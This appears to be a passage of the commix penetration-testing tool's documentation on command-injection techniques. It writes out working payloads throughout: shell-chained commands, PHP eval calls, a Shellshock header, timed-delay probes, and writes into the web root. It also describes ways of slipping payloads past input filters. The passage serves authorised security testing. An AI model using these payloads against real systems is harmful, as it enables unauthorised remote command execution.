**Commix** is capable of **detecting** and **exploiting** a wide range of **command injection** vulnerabilities across various scenarios. These techniques are broadly categorized based on how command execution results are observed by the attacker.

## Contents

- [Summary of Injection Techniques](#summary-of-injection-techniques)
- [Two separate choices: what is injected into, and how execution is proven](#two-separate-choices-what-is-injected-into-and-how-execution-is-proven)
- [Results-Based Injections](#results-based-injections)
- [Commix supports the following results-based injection techniques](#commix-supports-the-following-results-based-injection-techniques)
  - [1. Results-Based Classic Command Injection](#1-results-based-classic-command-injection)
    - [Example Payloads](#example-payloads)
    - [On Unix-like and on Windows targets](#on-unix-like-and-on-windows-targets)
  - [2. Dynamic Code Evaluation](#2-dynamic-code-evaluation)
    - [On Unix-like and on Windows targets](#on-unix-like-and-on-windows-targets-1)
  - [3. Shellshock (Bash Injection) Module](#3-shellshock-bash-injection-module)
    - [Example Header Injection](#example-header-injection)
- [Blind Injections](#blind-injections)
- [Commix supports the following blind injection techniques](#commix-supports-the-following-blind-injection-techniques)
  - [1. Boolean-Based Technique (Blind)](#1-boolean-based-technique-blind)
  - [2. Time-Based Technique (Blind)](#2-time-based-technique-blind)
    - [Example Payload](#example-payload)
    - [On Unix-like and on Windows targets](#on-unix-like-and-on-windows-targets-2)
    - [Against an evaluation sink (`--eval`)](#against-an-evaluation-sink---eval)
  - [3. File-Based Technique (Blind)](#3-file-based-technique-blind)
    - [On Unix-like and on Windows targets](#on-unix-like-and-on-windows-targets-3)
    - [Against an evaluation sink (`--eval`)](#against-an-evaluation-sink---eval-1)
    - [File-Based via a temporary directory](#file-based-via-a-temporary-directory)
    - [Checking for a boolean oracle first](#checking-for-a-boolean-oracle-first)
    - [Example Payload](#example-payload-1)
    - [Example Scenario](#example-scenario)
    - [Against an evaluation sink (`--eval`)](#against-an-evaluation-sink---eval-2)
    - [On Windows targets](#on-windows-targets)
- [Out-of-Band (OOB) Channel](#out-of-band-oob-channel)
  - [Example Payload](#example-payload-2)
  - [Reaching the server](#reaching-the-server)
  - [Recovering output](#recovering-output)
- [Recovering output from time-related techniques](#recovering-output-from-time-related-techniques)
- [Windows and Unix-like targets at a glance](#windows-and-unix-like-targets-at-a-glance)


### Summary of Injection Techniques

| Technique      | Type                      | Output Access             | Speed    | Requirements                                  |
|----------------|---------------------------|---------------------------|----------|-----------------------------------------------|
| Results-based  | Classic command injection | Direct (in response)      | Fast     | Output must be reflected                      |
| Results-based  | Classic code injection    | Direct (in response)      | Fast     | Output reflected; asked for with `--eval`     |
| Results-based  | Classic command injection | Direct (via env vars)     | Fast     | Bash-based CGI or similar setup (Shellshock)  |
| Boolean-based  | Blind command injection   | Indirect (via the page)   | Fast     | Shellshock confirmed, but nothing handed back |
| Boolean-based  | Blind command injection   | Indirect (via the page)   | Fast     | Page differs with the command's result        |
| Boolean-based  | Blind code injection      | Indirect (via the page)   | Fast     | As above; asked for with `--eval`             |
| Time-based     | Blind command injection   | Indirect (via timing)     | Slow     | Delay observable in response time             |
| File-based     | Blind command injection   | Indirect (via file)       | Moderate | Writable directory and file access            |

The **technique** says how a result comes back and is chosen with `--technique`; the **type** is what
the finding is reported as, and a whole class of technique can be asked for by it with `--type` -
`--type="c"` for the classic types above, `--type="b"` for the blind ones.

Where the output file is written - the web server's document root or a temporary directory such as
`/tmp` - is a mechanism of the file-based technique, not a technique of its own. Both are reported
as `File-based` and both are selected with `--technique=f`.

Out-of-band is not in the table above - it is not one of the techniques `--technique` chooses
between, and runs whenever `--oob` is given rather than being selected by a letter of its own. See
[Out-of-Band (OOB) Channel](#out-of-band-oob-channel) below.

### Two separate choices: what is injected into, and how execution is proven

A technique in the table above says **how execution is proven** - reflected output, a delay, a file,
a request to a server of your own. What is injected into is a separate choice: a shell the parameter
is spliced into, or a string the target evaluates as code. `--eval` makes the second one, and the two
compose, so a technique letter can be given either sink:

| Sink                           | `--technique=r`           | `--technique=b`         | `--technique=t`         | `--technique=f`         |
|--------------------------------|---------------------------|-------------------------|-------------------------|-------------------------|
| Shell (default)                | Classic command injection | Blind command injection | Blind command injection | Blind command injection |
| Evaluated code (with `--eval`) | Classic code injection    | Blind code injection    | Blind code injection    | Blind code injection    |

Anything `--technique` names here is tested against the shell only, and commix says so rather than
testing nothing. The out-of-band channel is separate from this choice entirely - carrying whichever
sink it is given, on its own `--oob` switch rather than a `--technique` letter.

Every technique works against both Unix-like and Windows targets. What changes is the payload:
cmd.exe chains commands on `&`, `&&`, `|` and `||` only, expands no arithmetic inside an argument,
prints quote characters literally, has no `sleep` and no comment character. Each section below ends
with what that means in practice, and the table at the bottom of this page summarises it.


---

### Results-Based Injections
In **results-based** command injection attacks, the response from the target application directly includes the output generated by the injected command. This immediate reflection of execution results makes these attacks the most **straightforward to detect and verify**, allowing attackers to receive instant feedback and iterate payloads rapidly. The visible output not only confirms successful injection but often reveals valuable system information, aiding further exploitation.

These techniques are particularly **highly effective** under the following conditions:

- The application **echoes or displays command output** verbatim within the HTTP response, providing a clear channel for feedback.
- There is **little to no output filtering, sanitization, or encoding** that could alter or obscure the injected command’s output, ensuring the attacker receives accurate data.
- The vulnerable injection point is embedded within a **system command execution context**, where user input is directly passed to shell commands or system calls without adequate validation or escaping.

Under these circumstances, results-based injections enable attackers to execute arbitrary commands with confidence and precision, making them a primary target during penetration testing and automated exploitation efforts.

### Commix supports the following results-based injection techniques:

#### 1. Results-Based Classic Command Injection

The **results-based technique** is the most common and direct method of exploiting command injection. It involves injecting malicious payloads using common shell metacharacters such as:

- `;` (command separator)
- `&&` (execute next only if previous succeeds)
- `||` (execute next only if previous fails)
- `|` (pipe output from one command into another)

These operators allow the attacker to either **chain commands** after legitimate ones or **bypass** the original command altogether. When the output is reflected in the web response, the attacker can confirm successful execution immediately.

##### Example Payloads

```bash
?id=1;id
?id=1&&whoami
?id=1|uname -a
```

##### On Unix-like and on Windows targets

The technique is the same on both, but the payload commix builds is not, because the output has to
be recognised in the response. On a Unix-like target the marker and the command are echoed around
each other in one command line:

```bash
127.0.0.1;printf %s\\040 TAG$((51+48))$(printf TAG)TAG;
```

Every POSIX payload prints with `printf` - one space to each word, the joining `echo` does - because
`printf` prints its arguments as they are. `echo` does not: on the shell `/bin/sh` usually is
(`dash`) it reads backslashes as escapes, so an output of `C:\temp\new` came back as a tab and a line
break and a `\c` cut the closing markers off, and on every shell an output starting `-n` is taken
for an option. The format itself is picked once per run out of four spellings of the one thing -
the space behind the conversion written as POSIX printf's own `\\040` or `\\40`, one to three octal
digits being read either way, and that space falling before each word rather than after, which
lands outside the markers the output is read between. The bytes are the same whichever comes up, so
what the four are for is leaving a filter no one string of the format to match. None of them spells
the conversion `%-s`, which `printf` reads the same as `%s`: a target filtering a bare `-` would
refuse every payload carrying one, and a filter on `-` is a thing targets do where one on `%s`
alone is not.

Each payload uses the one command only, so a filter refusing either name refuses the whole
payload rather than half of it. For a target that refuses `printf` by name, the `printf2echo`
tamper script turns every payload to `echo` - at the cost of what `echo` does to such outputs.

The heuristic test that opens the run is the one payload written with both names. It sends the
same proof three times, once behind each separator, and - unless the run has already had its
printing chosen for it - prints the first two with `printf` and the last with `echo`, each behind
its own pair of markers. The last is deliberate: written `;A&B|C`, the shell hands the middle one's
output to the last rather than back to the page, so the first and the last are the two that can be
read at all, and those are the two that carry a name each. An answer carrying one name and not the
other is the target's own word on which it still lets through, and commix says so and offers the
`printf2echo` script rather than reporting a parameter it could not reach. It is read as what is
worth trying rather than as something proven - each name went behind a separator of its own, and a
separator the target does not take answers the same as a name it refuses. Nothing is learned where
the filter refuses the request outright, since both names travel in the one request.

That is the whole payload by default. The shell's own word splitting hands the output back with every
run of whitespace a single space and its line breaks gone, which is the one thing the plain form
gives up. Pathname expansion is turned off first (`set -f`, in the shell that prints), so a `*`, `?` or `[..]`
of the output comes back as itself rather than as the target's files that match it; where a target
does not answer the payload carrying it, commix says so and reads the rest of the target without it.
With no separator at all there is nothing to join `set -f` on without bringing a separator in, so
there the plain reading still matches the output against files; the exact reading does not. Reading it exactly as printed takes a more complex payload, so it is the user's choice,
made once per target before the first command they asked for runs - never over an output already
read, since the only way to read that again is to run the command again, and a command with an
effect of its own would have it twice. commix first asks the target whether it has `awk`, by name and
without running it (`command -v awk`); only where it does is the question put:

```text
Do you want to preserve whitespace in command output? (more complex payloads) [y/N]
```

Answering `y` sends every command with its output handed to `awk` as an argument, its line breaks
marked and put back on this side. It is a payload several times the length of the plain one and
spells out `awk`, `LC_ALL`, `BEGIN`, `gsub` and `ARGV`, which is what a filter or a WAF in front of the
target can be watching for - so it is never sent unasked, and under `--batch` neither the question
nor the `awk` check is sent unless `--answers` names it with a yes. Each command runs exactly once in
the form chosen. Where a filter refuses the more complex payload outright, so that nothing at all
comes back, commix says so and reads the rest of the target the plain way.

The question is not put where there is no such payload to ask for: a Windows target, `--interpreter`,
and a run with a tamper script applied all keep to the one form they have. The other techniques -
boolean-based, time-based, file-based and the tempfile fallback - read the output a byte at a time
and hand it back exactly as printed whatever the answer.

cmd.exe expands no arithmetic inside an argument and its `echo` prints quote characters literally,
so on Windows the value is read out of a `for /f` loop and printed by `set /p`, which writes its
prompt without a trailing newline - the marker therefore arrives in one piece:

```bash
127.0.0.1&for /f "tokens=* eol=" %i in ('cmd /c "set /a (51+48)"') do @<nul set /p=TAG%iTAGTAG
```

Command execution follows the same shape, with the command in place of the sum:

```bash
127.0.0.1&for /f "tokens=* eol=" %i in ('cmd /c "whoami"') do @<nul set /p=TAGTAG%iTAGTAG
```

Only `&`, `&&`, `|` and `||` chain a command in cmd.exe. `;`, a newline and Ctrl-Z do not, so those
separators are not tried against a Windows target at all - what they would produce is another
argument of the target's own command, not a command of ours.

The output is taken from the page as it arrived, and read the way a browser shows it: the entities
it carries are resolved once, and nothing else is changed - a `%25`, a `%20` or a `\/` the command
printed comes back as it printed it (a `\/` inside a `JSON` answer is read as the `/` it stands for).
Only where the markers cannot be found in the page as it arrived - the target escaped the payload on
its way into the page - is the page read with its entities and per-cent escapes resolved first, and
then never so far as to reach into a marker: an output ending in `%` and a marker beginning `EF`
would otherwise be read as the single byte `%EF` stands for, leaving no marker to be found and the
command reported as one that printed nothing.

#### 2. Dynamic Code Evaluation

> Code injection is not command injection, and commix does not test for it unless asked: pass
> `--eval` (optionally naming a language, e.g. `--eval="php"`). Where the heuristic test sees a
> parameter reaching an evaluation function and the switch was not given, commix says so and asks.
> The switch chooses what is injected into; `--technique` still chooses how execution is proven,
> and the two combine. This section covers the results-based pairing; the time-based and file-based
> ones are described under their own techniques below.


The **Dynamic Code Evaluation** technique targets applications that unsafely execute user-supplied input by leveraging built-in language functions designed to evaluate or execute code strings at runtime. Common functions vulnerable to this abuse include `eval()`, `assert()`, `exec()`, and others that parse and run code dynamically within the application’s interpreter environment.

When user input is passed directly and unsafely to these functions without proper validation or sanitization, it allows attackers to inject and execute arbitrary code, leading to full control over the application’s runtime behavior. Unlike traditional command injection, which relies on shell metacharacters and external shell command execution, this technique operates **within the language interpreter itself**, often bypassing standard command parsing and escaping mechanisms.

Because the injected payload runs inline in the application’s process, **typical shell-based delimiters (`;`, `&&`, `|`) are usually unnecessary**, enabling more concise and stealthy injections. Additionally, this method can sometimes circumvent common filtering or sanitization techniques aimed at blocking shell metacharacters, making it especially dangerous.

This vulnerability is prevalent in dynamic languages such as PHP, Python, Ruby, and Perl, especially when developers inadvertently pass raw user input to code evaluation functions. The impact ranges from simple command execution to complete remote code execution (RCE), depending on the context and privileges of the vulnerable application.


```bash
<?php
  $input = $_GET['cmd'];
  eval($input);  // Unsafe: Directly evaluates user input
?>
```

**Example Payloads**

```bash
?cmd=system('id')
?cmd=echo shell_exec('uname -a')
?cmd=file_put_contents('/tmp/owned.txt','pwned')
```

If the output generated by these dynamic evaluation functions is directly echoed or included in the application’s HTTP response, the attacker can immediately observe the results of their injected code execution. This direct feedback loop classifies the attack as a results-based technique, allowing the attacker to quickly verify successful exploitation and iteratively refine payloads for deeper system compromise.

This technique uniquely combines elements of both command injection and code injection. Instead of merely injecting shell commands, the attacker injects code that is executed within the application’s own runtime environment, granting access not only to system-level commands but also to the internal logic and state of the application. This deeper integration significantly increases the attacker’s potential control, enabling them to manipulate application behavior, access sensitive data, or escalate privileges.

##### On Unix-like and on Windows targets

The place reached is the same - the application’s own interpreter - but the commands inside it are the target
shell's. Each is handed to the interpreter's own execution function as a string literal, so that a
`$` or a backtick the command carries reaches the shell rather than being read on the way: written
into the string the backtick operator reads, `printf a$c` ran as `printf a`, and a command carrying
a backtick closed the string, so nothing ran at all:

```bash
print(shell_exec('echo TAG').shell_exec('echo $((51+48))').shell_exec('echo TAG').shell_exec('echo TAG'))
```

On Windows they are chained with `&`, since a newline chains nothing in cmd.exe, and the value is
read out of a `for /f` loop so that it lands on a line of its own - `set /a` prints its answer
without one, and the marker either side of it has to stay separable:

```bash
print(shell_exec('echo TAG&for /f "tokens=* eol=" %i in (\'cmd /c "set /a (51+48)"\') do @echo %i&echo TAG&echo TAG'));
```

Where a [tamper script](https://github.com/commixproject/commix/wiki/Usage#available-tamper-scripts)
is rewriting the payload, the backtick operator is used instead and the command is the interpreter's
to read. Every script written for this grammar is written around that operator - the one answering a
sink that rejects a quote of either kind could not carry the literal's own quotes at all - so the
older form is what those runs send, at the cost of the two characters above.

The markers are read back with each kind of line break told apart from the others: a carriage
return a command printed is a byte of its output like any other, and marked as the same thing a
newline is marked as it came back as a newline. A Windows target's CRLF counts as the one break it
is rather than as two. Only the newlines an output ends with come off, the way a command
substitution drops them - so an output ending in a CRLF hands back the carriage return that break
left behind, the same as an output ending in one on its own does.

On a Windows target the results-based technique keeps the line breaks of a multi-line command such as `dir`, blank lines included, when the injection point is reached through `&` or `&&`. Under a pipe or an empty separator the output is still joined onto one line and blank lines are dropped, because the command is read through `for /f`; this is a limitation of those separators on Windows, not a setting.

This technique blends command injection with aspects of code injection, and when exploited successfully, can offer the attacker significant control over the target system.

When successfully exploited, dynamic code evaluation vulnerabilities can provide attackers with a powerful foothold on the target system, often leading to remote code execution (RCE) and full compromise, depending on the environment’s configuration and security controls.

#### 3. Shellshock (Bash Injection) Module

Unlike the techniques above, Shellshock is a **module**: it is reached by naming it with
`--module=shellshock` rather than through `--technique`, and it injects through HTTP headers
instead of a parameter. It is
described here because what it does with a confirmed injection point is results-based.

The well-known **Shellshock** vulnerability ([CVE-2014-6271](https://nvd.nist.gov/vuln/detail/CVE-2014-6271)) affects the **Bash shell** used by many Unix-like systems.

Shellshock allows remote attackers to execute arbitrary commands by injecting malicious function definitions into **environment variables**. commix tests the three headers that most commonly reach a CGI environment:

- `Cookie`
- `User-Agent`
- `Referer`

Each is tried with two payload shapes, [CVE-2014-6271](https://nvd.nist.gov/vuln/detail/CVE-2014-6271)
and [CVE-2014-6278](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6278), since a target
patched against one is not always patched against the other. `-p` restricts testing to a single
header.

When vulnerable CGI scripts or other Bash-executing services process these headers, the injected commands get executed.

##### Example Header Injection

```http
User-Agent: () { :; }; /bin/bash -c 'id'
```

This module can lead to **unauthenticated remote command execution (RCE)** and is especially dangerous in web server environments where Bash is exposed via CGI.

The module also works over the out-of-band channel: with `--oob`, execution is proven and commands
are run through an OAST interaction rather than the CGI response, which reaches targets whose output
is discarded or never rendered.

---

### Blind Injections

In **blind command injection** scenarios, the target server executes the injected commands, but **does not include the output** of those commands in the HTTP response. As a result, attackers receive no direct feedback or visible confirmation of successful execution. Instead, they must rely on **indirect inference techniques**, such as analyzing differences in response times, application behavior, or side effects caused by the injected commands. This lack of explicit output makes blind injections more challenging to exploit, often requiring creative and time-consuming methods to confirm and extract information from the target system.

#### One last check, once every technique that rests on inference has had its turn

A results-based or dynamic-code finding is confirmed by an echoed value - the target's own response carries back exactly what was asked for, and nothing further is needed. Neither does a file-based or an out-of-band one: a six-character tag this run invented, written to a file and then fetched out of the web root, or a hostname only this run knows being resolved, is not something a target produces without having run the command. What is left rests on inference alone - boolean-based, time-based, and the tempfile-based fallback, whose file is read back by a command of its own and weighed as a page because there is no URL to fetch it through - and any of those can occasionally answer yes to a question that was never really being asked: a slow backend read as a deliberate delay, or a page that happens to vary with what was sent rather than with whether it ran.

Once detection has gone through every applicable technique for a parameter, and every technique that came back positive for it is boolean-based or time-based, commix asks the injection point as a whole the same kind of question its own detection already asks of each payload - said once, as `Checking if the injection point on <parameter> is a false positive`, rather than once per technique. A boolean-based finding is asked three more true and false questions it has not been asked before, and every one has to come back the way it was asked: a page that refuses at random, taken for one of the two answers, agrees with a few of them by chance and not with all. A time-based finding is asked a short run of known true and false relationships that a real delay answers consistently and a slow backend does not. One technique that passes is enough for the parameter; failing drops it back to *not injectable*, even where an earlier technique appeared to confirm it; passing it is what the `[y/N]` prompt to keep testing other parameters is answering for. A finding taken back this way is also removed from the session file, so a later run does not resume it. So is one whose pass is left before this question has been answered - moved on to the next parameter, quit at a prompt, or cut short by a lost connection - so an unasked finding is not resumed later as a confirmed one; a finding an earlier run had already confirmed is kept. A boolean-based finding read through an answer named with `--string`, `--not-string`, `--regexp` or `--code` is not asked again. A tempfile-based finding whose created file was read back through the page, rather than timed, is asked again the same way a boolean-based one is.

Before any of that, each answer a boolean-based test reads is asked once more with the question written differently, and only the parts of the page that come back the same way are read as the answer from then on. A page that prints something derived from what it was sent - a digest or an avatar link built from the value - changes there with every wording, so that part is never taken for a command's answer. Where the answer sits on a line of its own beside such a part, that line alone is read, by whether it is there. Where the two share one line, the answer changes with the wording too and is turned down with it.

### Commix supports the following blind injection techniques:

#### 1. Boolean-Based Technique (Blind)

This method chains a **test** onto the injected command and reads the answer off **the page itself**.
Nothing of the output comes back, but an application that branches on whether the command succeeded -
`Host is up` against `Host is down`, `seems to be up and running` against `seems to be down` - still
answers one question about what happened. A question with a yes and a no is all a search needs, so
each byte of the output is found by halving the range its ordinal sits in.

Where the output repeats itself, the bytes already read are halved instead of the whole range - a
path, an identifier or a listing says the same things over again, and the second half of such an
output is far cheaper to read than the first. It is only done where the repetition is there to be
used: asking about that smaller set and being wrong costs the questions it took plus the halving it
was meant to save, so an output of mostly distinct bytes is read the plain way rather than the
clever one.

It is the cheapest of the blind techniques: every question costs one request and no delay at all,
where the time-based technique pays a `sleep` for each one. Because nothing is being measured,
requests may also overlap freely - `--threads` speeds it up in a way it cannot speed up a technique
that reads its answer from the clock.

**How a true answer is told from a false one.** By default commix works it out for itself: the two
questions it asks during detection have known answers, so the pages they come back with become the
definition of yes and no, and every later answer is read against them. This is calibrated rather
than compared to a threshold, because what a condition changes can be two characters of a page that
is otherwise thousands - a difference no ratio of the whole page would notice.

Where the automatic reading is not enough, say what a true answer looks like:

| Option | A true answer is one where |
|--------|----------------------------|
| `--string=STR` | the response contains `STR` |
| `--not-string=STR` | the response does not contain `STR` |
| `--regexp=RE` | the response matches `RE` |
| `--code=N` | the response status is `N` |

> [!NOTE]
> - Anchor a `--string` to where the result is printed rather than to its words alone. A page that
>   explains itself carries those words in its prose too, and a pattern matching those matches every
>   response.
> - The response is its headers as well as its body, so an answer the application carries in a
>   `Set-Cookie`, a `Location` or any header of its own is as usable as one it renders.
> - `--regexp` is matched without regard to case, and `^` and `$` read the lines of the response
>   rather than the whole of it.
> - Detection asks the target to print something unguessable and measure it, so a page that merely
>   differs between two requests is not mistaken for one that ran a command.
> - Which separator carries the answer matters more here than elsewhere. With `;` every command runs
>   and the exit status is the last one, so an application that appends anything after the injection
>   point - a redirection, another argument - discards the test's result. `&&` survives that, being
>   short-circuiting.
> - The separators it can ask with are `;`, `&&`, `|` and a newline. `&` backgrounds what it chains,
>   so a variable set before the test is gone by the time it runs, and `||` would need a bare pipe to
>   index the output - a second separator either way, so neither is asked rather than reaching for one.
> - Windows targets answer differently. cmd.exe hands no exit status back to a page that shows only
>   what a command printed, so there the test prints a marker instead of gating the script, and the
>   answer is still the difference between the two pages rather than the marker itself - which also
>   shows up in the command line a target echoes, whether the test held or not.
> - It also serves the `shellshock` module. Where that module confirms a target but the target hands
>   nothing back, a test chained with `|| exit` leaves the shell before the CGI script runs, so the
>   page the server serves when there is no script is the "no" and the ordinary page is the "yes".
>   Engaged by itself, and only after the same calibration as anywhere else.
> - A question that reads as neither true nor false - a lagging response under `--threads`, most
>   often - is asked once more before that byte is given up on. One still unresolved after the retry
>   is marked `?` in the output rather than dropped from it, the same way the time-related techniques
>   already mark theirs.
>   A page that resembles neither of the two the oracle was taught on - a maintenance page, a gateway
>   error, a block notice - is read the same way, as no answer, rather than as whichever of the two it is
>   nearer to. Where the length of the output cannot be read, commix says so instead of reporting an empty
>   output. `--retry-on` names a transient page that should simply be asked again. Two cases are not caught:
>   true and false pages that share little with each other, and an error rendered inside the site's own
>   template, which looks like an answer.
> - Once the target has answered inconsistently - a question that read as neither answer, or a boolean finding
>   taken back as a false positive - every byte found from then on is asked for again by name, the other way
>   round ("is it not this one?"), by a vote of three. A byte that does not hold is read again, and one that
>   never does is marked `?` rather than printed as though it had been read. The length of the output is not
>   asked again this way.
>   Which of the two answers a page is comes from the text only one of them holds, taken where the two pages
>   the oracle was taught on disagree: a notice or a banner that appears on every page after that does not turn
>   a true answer into a false one. Where the two disagree in more than eight places, or over a stretch longer than
>   twenty thousand characters, there is no such text and the answer is read from how much each page resembles
>   the response instead.
> - A finding on `|` with the commands written with backticks proves execution on every target, but reads output
>   back only on some. Such a finding is set aside while the passes still ahead look for a boundary that is known to
>   carry the retrieval, and a readable one found there replaces it. Where none is found it stands, and the first
>   time output is asked for, one character with a known answer is asked through it first. If that character comes
>   back, the output is read as on any other boundary. If not, commix says that command execution was confirmed but
>   the output cannot be retrieved through it, and asks nothing more, rather than printing `?` for every byte.
>   Backticks asked for with `--tamper=backticks` are kept as given; such a finding is still set aside while the
>   passes ahead look for a separator that carries the retrieval through them.
> - A named answer is applied as given, to every page. A page from something in front of the target - an
>   "unavailable" notice, a gateway error - is read as that answer: `--string` reads it as false and `--code` as
>   true where the page carries that status, so a byte or a length can come back wrong without being marked.
>   `--retry-on` names such a page, so the question is asked again instead. Without a named answer the same
>   page is read as no answer, as above.
> - `--code` compares the status of the answers the target serves, an HTTP error status included: a false answer
>   that comes back as a `500` is read by its status like any other (for example `--code=200`).
> - Without a named answer the pages are compared, not their status. Where the two answers differ by their status
>   alone, the parameter is not found that way, and commix says so once, naming the status to give with `--code`.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/POST/blind.php" --data="addr=127.0.0.1" --technique=b
```

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/GET/blind_exit_status.php?addr=127.0.0.1" \
  --technique=b --string="<b>Host is up" --os-shell
```


> [!NOTE]
> - Before this technique compares pages, the parts of the target's page that move on their own are measured (about half a second per target), unless `--string`, `--not-string`, `--regexp` or `--code` already names what an answer looks like. The "keep testing the others?" question follows each new finding.

#### 2. Time-Based Technique (Blind)

This method involves injecting **delay-inducing commands** (e.g., `sleep`, `timeout`) and measuring the **server's response time**.

If the server response is significantly delayed, it indicates successful command execution. This technique is useful for:

- Evaluating **`true`/`false`** conditions
- Extracting information bit-by-bit using conditional logic
- Bypassing output filtering or logging

##### Example Payload

Rather than a bare `; sleep 5`, commix delays *conditionally*: it captures a value and multiplies the
delay by a comparison, so the response is delayed only when the comparison holds. That is what turns
a delay into a single bit of information.

```bash
127.0.0.1;RYUS=$(printf SSJHFA);RYUS1=${#RYUS};sleep $((5*(6==$RYUS1)));
```

The comparison is evaluated inside shell arithmetic, so the payload needs no `if`/`then`/`fi` keywords and no operator beyond its own separator. 

A payload chained with `|` ends on `cat>/dev/null||:` rather than on a bare `:`. A shell only has to wait for the last command of a pipeline, and ksh waits for nothing else: with `:` last, a target that reads only standard output (PHP's `shell_exec()`, for example) got its answer back while the `sleep` was still running, so no delay was ever seen. `cat` reads the pipe to its end, so the pipeline lasts as long as the `sleep`; anything the application appends after the parameter lands on the `:` behind `||`, which ignores it as before. The ending has no space and no `-`, so a tamper script that rewrites either has nothing extra to deal with. The same ending is used by the file-based and out-of-band payloads that use a pipe.

##### On Unix-like and on Windows targets

cmd.exe has neither `sleep` nor arithmetic it can compare inline, so the same idea is expressed with
the tools it does have: a value is read out of a `for /f` loop, compared by `if`, and the delay is a
`ping` that never reaches anywhere:

```bash
127.0.0.1&for /f "tokens=* eol=" %i in ('cmd /c "echo TAG"') do cmd /c if %i == TAG ping -n 6 127.0.0.1 >nul&rem 
```

`ping -n N 127.0.0.1` waits about `N-1` seconds and is on every Windows, including the versions
without `timeout`; it also starts at once, where a PowerShell launch costs a second or two of its own
and varies from call to call - noise a timing measurement cannot afford.

The comparison runs through a `cmd /c` of its own. `IF`'s comparison operators are a command
extension, and the shell that cmd.exe spawns for the right-hand side of a pipe starts without
extensions enabled - so on a payload chained with `|` or `||` the test would never run, no delay
would be asked for, and the separator would read as not injectable.

Two further details follow from cmd.exe's `IF`:

- **Lengths are compared with `GEQ`**, not `==`, so the length can be binary searched rather than
  walked. An equality test only ever answers the one candidate it is given.
- **Characters are compared as numbers.** `IF` compares strings by locale collation, where `M GEQ a`
  holds, so the ordinal is worked out on the target - `[int][char](...)` in PowerShell, or, on the
  unconditional separator (`&`), two hex digits from `certutil -encodehex` on the command's own
  output, compared the same way a fixed-width hex pair sorts as the byte it stands for. The hex form
  exists because `set` gives a raw, unescaped `^` in that output a second, corrupting pass of
  cmd.exe's own caret-escape handling - silent and consistent, not a flaky read - which hex digits,
  carrying no such meaning to `cmd.exe`, are never subject to. Every separator reads through
  `certutil`.

On a payload chained with `|` or `||` the stages (write the output, hex-encode it, compare a byte)
are run in turn through nested `for /f` loops instead of being joined with `&`, which a filter that
lets only the pipe through would block. A nested loop runs once per line its command prints, so each
stage is piped into an `echo` that hands over exactly one; the command itself is carried in hex in a
small batch file that runs it once, so the second parse cmd.exe gives a pipe's right-hand side cannot
alter its quotes, operators or brackets; and the byte is picked by the offset `certutil` writes at
the start of each line. The tempfile-based payloads sequence their write and read the same way.

Every other separator reads the same way, its stages joined with `&` instead: the command goes to the
target in hex and is run from the batch file, so a command holding `)`, `^`, `%`, quotes or several
lines reaches the shell as it was typed, and the byte is picked by its offset on every separator. The
length of the output is the size of the file it was written to, so it counts the same bytes the
characters are read from - a multi-line answer keeps its line breaks, the carriage returns dropped and
the closing break left off, and is read to its end.

##### Against an evaluation sink (`--eval`)

Nothing comes back from a blind evaluation sink either, so the same question is put to the language
instead of to the shell: the command runs inside the string being evaluated, the language measures
its output, and the delay is conditional on the measurement.

```php
test{${sleep(5*(6==strlen(rtrim(`echo SSJHFA`, chr(10)))))}}
```

Three things follow from the measuring happening in the interpreter rather than the shell:

- **A payload that reached the sink but read nothing does not delay.** That is the same guard
  against a false positive that the command payloads get from comparing a marker back.
- **One payload serves both operating systems.** `strlen` and `ord` answer the same on either, and
  the shell underneath is only ever asked to run the command - where a command payload needs an
  entirely separate cmd.exe form, this one needs none.
- **Trailing newlines are dropped, and nothing else is.** A shell's command substitution drops
  them and stops at the first byte that is not one, so the trim is asked for that byte alone -
  `rtrim(..., chr(10))` rather than a bare `rtrim()`, which takes a space or a tab the command
  printed along with them. The length reported here is then the length every other technique
  reports for the same command.

Characters are recovered the same way, one comparison at a time:

```php
test{${sleep(5*(76<=ord(substr(rtrim(`uname`, chr(10)),0,1))))}}
```

Although slower due to its indirect nature, this technique is effective in **highly restrictive environments** where output channels are blocked or sanitized.

#### 3. File-Based Technique (Blind)

The command output is **not directly returned** in the HTTP response, so it is retrieved through a
file the target writes instead of through the response itself. This approach involves **redirecting the output of injected commands to a file on the server’s filesystem**. The attacker then attempts to access this file through the web server or other available means. This technique is effective when the application suppresses direct output but allows writing files to a location served by the web server.

```bash
; whoami > /var/www/html/output.txt
```

If the file is served by the web server, the attacker can retrieve it with:

```
http://target/output.txt
```

The technique is useful when:

- Output is suppressed in the HTTP response
- Filesystem write access is available
- Static file retrieval is possible

The file is what the command output is read from, so it stays on the target while the run needs it.
At the end commix deletes it automatically, without asking, whatever the run was asked to do with
it - and a file it could not remove is named with its full path, so nothing is left where you did
not see it:

```
[info] Files left behind: /var/www/html/OUT.txt.
```

A run that resumes a stored finding and runs a command through it writes the file again, so it
deletes it again - also when an earlier run had already deleted it. A resumed run that runs no
command does not write the file, and says instead that it was already deleted.

##### On Unix-like and on Windows targets

Only the writing differs. A Unix-like target redirects, and the marker or the command output goes
straight into the file under the web root:

```bash
127.0.0.1;printf TAG >/var/www/html/OUT.txt;
127.0.0.1;whoami >/var/www/html/OUT.txt;
```

A Windows target writes with PowerShell's `Set-Content`, and redirects for command output:

```bash
127.0.0.1&powershell.exe Set-Content C:\inetpub\wwwroot\OUT.txt 'TAG'&rem 
127.0.0.1&whoami >C:\inetpub\wwwroot\OUT.txt&rem 
```

The trailing `&rem ` is there because these payloads end on a filename or a quoted literal, and an
application that appends anything of its own after the parameter - a closing quote, another argument
- would otherwise append it *inside* that filename. cmd.exe has no comment character, but `rem`
ignores whatever follows it. On a Unix-like target the same job is done by ` #`.

##### Against an evaluation sink (`--eval`)

The command still writes its output to a file that is then fetched over HTTP - what changes is only
how the command is reached: through the string the target evaluates rather than through a shell the
parameter is spliced into. The redirection is the shell's own, so one payload serves either
operating system and there is no separate Windows form:

```php
test{${`echo TAG >/var/www/html/OUT.txt`}}
test{${`whoami >/var/www/html/OUT.txt`}}
```

##### File-Based via a temporary directory

When the web root (e.g., `/var/www/`) is **not writable**, the attacker can use temporary directories like:

- `/tmp`
- `/var/tmp`

These directories are usually writable by the web server user (e.g., `www-data`), allowing attackers to store output there.

However, since these files may not be directly accessible via the web interface, the attacker can combine this method with a **time-based readout** to infer the contents.

##### Checking for a boolean oracle first

Because this technique already writes the command's output to a file, it can also read that file the
cheap way the boolean-based technique does - a byte at a time, calibrated against the target's own
